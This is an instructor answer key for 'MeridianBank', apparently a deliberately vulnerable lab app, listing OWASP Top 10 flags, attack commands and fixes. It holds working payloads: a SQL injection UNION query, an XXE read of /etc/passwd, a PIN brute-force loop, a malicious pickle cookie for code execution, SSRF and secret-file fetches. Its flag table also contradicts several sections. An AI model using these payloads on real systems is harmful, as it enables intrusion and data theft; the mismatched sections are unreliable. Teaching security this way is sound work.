# MeridianBank — Instructor Solution Guide

> ⚠️ **Canonical, always-current walkthrough is the in-app guide:** `…/labs/guide/lab2`
> (bilingual, step-by-step). The flag table below is current, but these vulns changed type —
> use the in-app guide for: **A01** (forced browsing), **A02** (XOR + hardcoded key),
> **A03** (Reflected XSS), **A05** (exposed debug endpoint).

**Confidential — answer key.** Commands assume `URL=http://localhost:8002`.

```bash
URL=http://localhost:8002
```

| # | Category | Flag |
|---|----------|------|
| A01 | Broken Access Control (forced browsing) | `FLAG{bank_a01_forced_browse_accounts}` |
| A02 | Cryptographic Failures (XOR + hardcoded key) | `FLAG{bank_a02_hardcoded_key_cipher}` |
| A03 | Injection (Reflected XSS) | `FLAG{bank_a03_reflected_xss}` |
| A04 | Insecure Design | `FLAG{bank_a04_negative_transfer_minted_money}` |
| A05 | Security Misconfiguration (debug endpoint) | `FLAG{bank_a05_debug_endpoint_exposed}` |
| A06 | Vulnerable & Outdated Components | `FLAG{bank_a06_xxe_file_disclosure}` |
| A07 | Identification & Auth Failures | `FLAG{bank_a07_pin_bruteforced}` |
| A08 | Software & Data Integrity Failures | `FLAG{bank_a08_pickle_cookie_rce}` |
| A09 | Logging & Monitoring Failures | `FLAG{bank_a09_fraud_unlogged}` |
| A10 | SSRF | `FLAG{bank_a10_ssrf_internal_admin}` |

> **Dependency chain:** A05/A03 (recover account numbers + secrets) → A07 (brute the vault PIN
> → admin) → A09 & A10 (admin-only). A01, A02, A04, A06, A08 are independent (need any customer login).

Helper — log in as a customer and keep the session cookie:
```bash
curl -s -c jar -d "account_no=10000001&pin=4821" "$URL/login" -o /dev/null
```

---

## A01 — Broken Access Control (IDOR)
`GET /statement/<account_no>` never checks ownership.
```bash
curl -s -b jar "$URL/statement/10000000" | grep -o "FLAG{[^}]*}"
```
The vault account's transaction memo discloses the flag.
**Flag:** `FLAG{bank_a01_idor_viewed_foreign_account}`
**Fix:** authorize every object access against the session identity.

---

## A02 — Cryptographic Failures
The `customers.ssn_enc` column is "encrypted" with **base64** (reversible, not encryption).
Dump it via A03 or `/backup.sql` (A05), then decode the admin row:
```bash
echo 'RkxBR3tiYW5rX2EwMl9waW5fd2Vha2x5X2VuY3J5cHRlZH0=' | base64 -d
```
**Flag:** `FLAG{bank_a02_pin_weakly_encrypted}`
**Fix:** real authenticated encryption (AES-GCM) with managed keys; never store SSNs/PINs
recoverably; don't store the PIN at all — store a slow salted hash.

---

## A03 — SQL Injection
`GET /search?q=` concatenates input. The query returns **3 columns** (`account_no, name, balance`).
```bash
curl -s "$URL/search?q=x'%20UNION%20SELECT%20k,v,0%20FROM%20app_config--%20-"
```
Dumps `session_secret`, `db_password`, and the flag. (`sqlmap -u "$URL/search?q=a" --dump` also works.)
**Flag:** `FLAG{bank_a03_sqli_dumped_accounts}`
**Fix:** parameterized queries; least-privilege DB account; generic errors.

---

## A04 — Insecure Design (negative transfer)
The transfer amount isn't validated `> 0`. The sender is debited by `amount`; a **negative**
amount therefore *credits* the sender.
```bash
curl -s -b jar -d "to_account=10000002&amount=-500" "$URL/transfer" | grep -o "FLAG{[^}]*}"
```
**Flag:** `FLAG{bank_a04_negative_transfer_minted_money}`
**Fix:** validate amount `> 0` server-side; double-entry ledger that must balance; threat-model
money movement; maker/checker on transfers.

---

## A05 — Security Misconfiguration
```bash
curl -s "$URL/robots.txt"
curl -s "$URL/.env"        # SECRET_KEY, DB_PASSWORD, FLAG
curl -s "$URL/backup.sql"  # full customer dump incl PINs + ssn_enc
```
Debug mode is on → tracebacks leak internals (trigger via the A03 error).
**Flag:** `FLAG{bank_a05_exposed_env_and_debug}`
**Fix:** disable debug in prod; block dotfiles/backups at the web server; secrets in a vault.

---

## A06 — Vulnerable & Outdated Components (XXE)
`POST /import` parses XML with `resolve_entities=True, load_dtd=True` on an **outdated lxml**.
Classic XXE — read a server file with a `SYSTEM` external entity:
```bash
curl -s -b jar "$URL/import" --data-urlencode 'xml=<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///app/secret_a06.txt">]>
<r>&xxe;</r>' | grep -o "FLAG{[^}]*}"
```
(`file:///etc/passwd` also works to show real file disclosure.)
**Flag:** `FLAG{bank_a06_xxe_file_disclosure}`
**Teaching note:** `pip-audit` flags the pinned `lxml==4.9.2`.
**Fix:** disable DTDs/external entities (`resolve_entities=False`, `no_network=True`), prefer
`defusedxml`, and keep dependencies patched.

---

## A07 — Identification & Authentication Failures (PIN brute force)
4-digit PIN, no lockout, no rate limit. The vault/admin account is `10000000`:
```bash
for pin in $(seq -w 0000 9999); do
  code=$(curl -s -o /dev/null -w "%{http_code}" -c /tmp/vj -d "account_no=10000000&pin=$pin" "$URL/login")
  [ "$code" = "302" ] && { echo "PIN=$pin"; break; }
done
curl -s -b /tmp/vj "$URL/dashboard" | grep -o "FLAG{[^}]*}"
```
(The seeded PIN is `4242`.) The admin dashboard shows the flag.
**Flag:** `FLAG{bank_a07_pin_bruteforced}`
**Fix:** rate limiting + lockout/backoff, longer credentials, MFA, and **log failed logins** (A09).

---

## A08 — Software & Data Integrity Failures (pickle cookie RCE)
The `device` cookie is a base64 **pickle** that the server deserializes on `/welcome`.
Forge a malicious pickle (run locally, then send the result as the cookie):
```python
import pickle, base64, builtins
class E:
    def __reduce__(self):
        return (builtins.eval, ("open('/app/secret_a08.txt').read()",))
print(base64.b64encode(pickle.dumps(E())).decode())
```
```bash
curl -s -b "device=<paste-base64>" "$URL/welcome" | grep -o "FLAG{[^}]*}"
```
Full command execution works too: `(__import__('subprocess').check_output,(['id'],))`.
**Flag:** `FLAG{bank_a08_pickle_cookie_rce}`
**Fix:** never deserialize untrusted data with pickle; use signed (HMAC) or plain JSON tokens;
verify integrity before processing.

---

## A09 — Security Logging & Monitoring Failures
With the admin session (A07), read the fraud feed:
```bash
curl -s -b /tmp/vj "$URL/admin/audit" | grep -o "FLAG{[^}]*}"
```
Your brute force, negative transfer and IDOR access appear nowhere.
**Flag:** `FLAG{bank_a09_fraud_unlogged}`
**Fix:** log auth failures, access-control denials, and high-risk transactions; centralize,
alert on thresholds, and test detection.

---

## A10 — Server-Side Request Forgery
The admin "webhook tester" (`POST /admin/webhook`) fetches any URL server-side.
```bash
curl -s -b /tmp/vj --data-urlencode "url=http://127.0.0.1:8002/internal/admin" \
  "$URL/admin/webhook" | grep -o "FLAG{[^}]*}"
```
**Flag:** `FLAG{bank_a10_ssrf_internal_admin}`
**Fix:** allow-list destinations; validate the resolved IP (block loopback/RFC1918/metadata)
post-DNS; disable redirects; isolate egress (the hardened compose puts the app on an `internal` network).

---

## Reset
```bash
curl -s "$URL/instructor/reset?key=reset-meridian"
```
